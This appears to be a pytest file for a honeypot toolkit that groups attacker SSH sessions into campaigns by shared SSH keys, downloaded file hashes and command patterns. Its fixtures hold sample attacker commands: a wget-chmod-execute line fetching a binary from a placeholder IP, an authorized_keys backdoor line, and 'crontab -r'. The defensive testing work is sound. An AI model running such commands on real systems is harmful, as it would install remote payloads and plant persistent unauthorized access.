from helpers import T0, make_session
from test_indicators import fake_key

from honeylab.campaigns import FILE, KEY, SHAPE, group_sessions, links
from honeylab.sessions import Download

SCRIPT = ["cd /tmp; wget http://198.51.100.20/x; chmod +x x; ./x", "rm -rf x"]


def session(n: int, commands=(), downloads=()):
    s = make_session(list(commands))
    s.id, s.src_ip = f"{n:012x}", f"198.51.100.{n}"
    s.downloads = list(downloads)
    return s


def key_line(material: str) -> str:
    return f"echo ssh-ed25519 {material} x >> ~/.ssh/authorized_keys"


def test_links_of_a_session():
    s = session(1, [key_line(fake_key())] + SCRIPT, [Download(T0, "http://x/a", "a" * 64)])
    kinds = {kind for kind, _ in links(s)}
    assert kinds == {KEY, FILE, SHAPE}


def test_trivial_sessions_have_no_links():
    assert links(session(1, ["uname -a", "exit"])) == set()


def test_same_key_links_different_scripts():
    key = key_line(fake_key())
    (group,) = group_sessions([session(1, [key, "uname"]), session(2, [key, "w; id"])])
    assert len(group.sessions) == 2 and {k for k, _ in group.links} == {KEY}


def test_links_chain():
    a = session(1, [key_line(fake_key(body=b"\x01" * 32))])
    # b's extra command gives it a different shape, so only the key and file link.
    b = session(
        2, [key_line(fake_key(body=b"\x01" * 32)), "crontab -r"], [Download(T0, "u", "f" * 64)]
    )
    c = session(3, [], [Download(T0, "v", "f" * 64)])
    (group,) = group_sessions([a, b, c])
    assert {s.id for s in group.sessions} == {a.id, b.id, c.id}
    assert {k for k, _ in group.links} == {KEY, FILE}


def test_unlinked_and_lone_sessions_are_left_out():
    alone = session(1, SCRIPT)
    nothing = session(2, ["exit"])
    assert group_sessions([alone, nothing]) == []


def test_shared_recon_does_not_link():
    assert (
        group_sessions([session(1, ["uname -a", "exit"]), session(2, ["uname -a", "exit"])]) == []
    )


def test_same_script_from_different_servers_links():
    other = [SCRIPT[0].replace("198.51.100.20", "203.0.113.9"), SCRIPT[1]]
    (group,) = group_sessions([session(1, SCRIPT), session(2, other)])
    assert {k for k, _ in group.links} == {SHAPE}


# --- campaigns and their ids -------------------------------------------------------------


def at(s, minutes: int):
    from datetime import timedelta

    s.start = s.end = T0 + timedelta(minutes=minutes)
    return s


def test_campaign_summary():
    from honeylab.campaigns import find_campaigns

    a, b = at(session(1, SCRIPT), 0), at(session(2, SCRIPT), 30)
    b.src_ip = a.src_ip  # same source, two connections
    (c,) = find_campaigns([b, a])
    assert c.id.startswith("S-") and len(c.id) == 10
    assert [s.id for s in c.sessions] == [a.id, b.id]
    assert c.sources == 1 and (c.last_seen - c.first_seen).seconds == 1800


def test_key_anchors_the_id_over_shape():
    from honeylab.campaigns import find_campaigns

    key = key_line(fake_key())
    (c,) = find_campaigns([session(1, [key, *SCRIPT]), session(2, [key, *SCRIPT])])
    assert c.anchor[0] == KEY and c.id.startswith("K-")


def test_id_is_stable_as_sessions_join():
    from honeylab.campaigns import find_campaigns

    first = [at(session(1, SCRIPT), 0), at(session(2, SCRIPT), 5)]
    later = [*first, at(session(3, SCRIPT), 60), at(session(4, SCRIPT), 90)]
    assert find_campaigns(first)[0].id == find_campaigns(later)[0].id


def test_id_does_not_depend_on_input_order():
    import random

    from honeylab.campaigns import find_campaigns

    ss = [at(session(i, SCRIPT if i % 2 else [key_line(fake_key())]), i) for i in range(1, 9)]
    shuffled = ss[:]
    random.Random(3).shuffle(shuffled)
    assert [c.id for c in find_campaigns(ss)] == [c.id for c in find_campaigns(shuffled)]
